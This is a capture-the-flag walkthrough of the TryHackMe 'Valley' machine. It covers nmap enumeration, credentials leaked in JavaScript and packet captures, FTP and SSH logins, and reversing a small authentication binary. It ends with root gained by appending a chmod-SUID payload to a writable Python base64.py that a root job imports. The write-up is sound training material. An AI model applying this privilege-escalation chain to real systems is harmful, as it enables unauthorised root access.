---
title: "TryHackMe Valley Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-09-22 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,Valley,Walkthrough,Linux]
image :
    path : /assets/img/valley/banner.png
---

- Valley is a Linux Medium level machine on TryHackMe . we find a hidden dev login whose credentials leak in the client side javascript , use them for FTP to grab some packet captures , sniff more credentials out of the traffic , reverse a small authentication binary for the next user , and finish by abusing a writable python library that root imports .

| Name       | Valley    |
| ---------- | --------- |
| Level      | Medium    |
| Technology | Linux     |
| Platform   | Tryhackme |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- the full nmap scan shows SSH , HTTP and an FTP server on a high port .

```bash
nmap -sC -sV -p- 10.10.49.210 --min-rate=1000
```

```
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp    open  http    Apache httpd 2.4.41 ((Ubuntu))
37370/tcp open  ftp     vsftpd 3.0.3
```

- the website is a photo gallery . browsing the numbered image pages leads to a hidden dev area , and the client side javascript gives away a set of credentials in plain text .

```javascript
username === "siemDev" && password === "california"
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- anonymous FTP was closed , but `siemDev:california` logged straight in on port 37370 , and the share held three packet captures .

```bash
ftp 10.10.49.210 37370
ftp> mget *
```

```
siemFTP.pcapng
siemHTTP1.pcapng
siemHTTP2.pcapng
```

- opening the captures , one of the HTTP streams contained a login POST with another user's credentials .

```
uname=valleyDev&psw=ph0t0s1234&remember=on
```

- those worked over SSH , giving me a shell as valleyDev .

```bash
ssh valleyDev@10.10.49.210
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- in `/home` there was a statically linked ELF binary , `valleyAuthenticator` , owned by valley . i copied it back to my machine and dug through its strings , which revealed a username and a hash that cracked to a password .

```bash
file valleyAuthenticator
./valleyAuthenticator
```

```
username: valley
password: liberty123
```

- that let me `ssh valley@10.10.49.210` and grab the user flag . checking group membership , valley is in the `valleyAdmin` group , and that group owns a very interesting file : python's own `base64.py` is writable .

```
uid=1000(valley) gid=1000(valley) groups=1000(valley),1003(valleyAdmin)
-rwxrwxr-x 1 root valleyAdmin 20K Mar 13 2023 /usr/lib/python3.8/base64.py
```

- a root process imports `base64` on a schedule , so whatever i add to `base64.py` runs as root . i appended a line to make bash SUID .

```python
import os
os.system("chmod u+s /bin/bash")
```

- after the root job ran , `/bin/bash -p` dropped me into a root shell to read the final flag .

```bash
/bin/bash -p
# cat /root/root.txt
```

- Valley is a really enjoyable medium box , it touches client side secrets , FTP , packet capture analysis , a bit of binary reversing and a classic writable library privesc , all in one clean chain .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
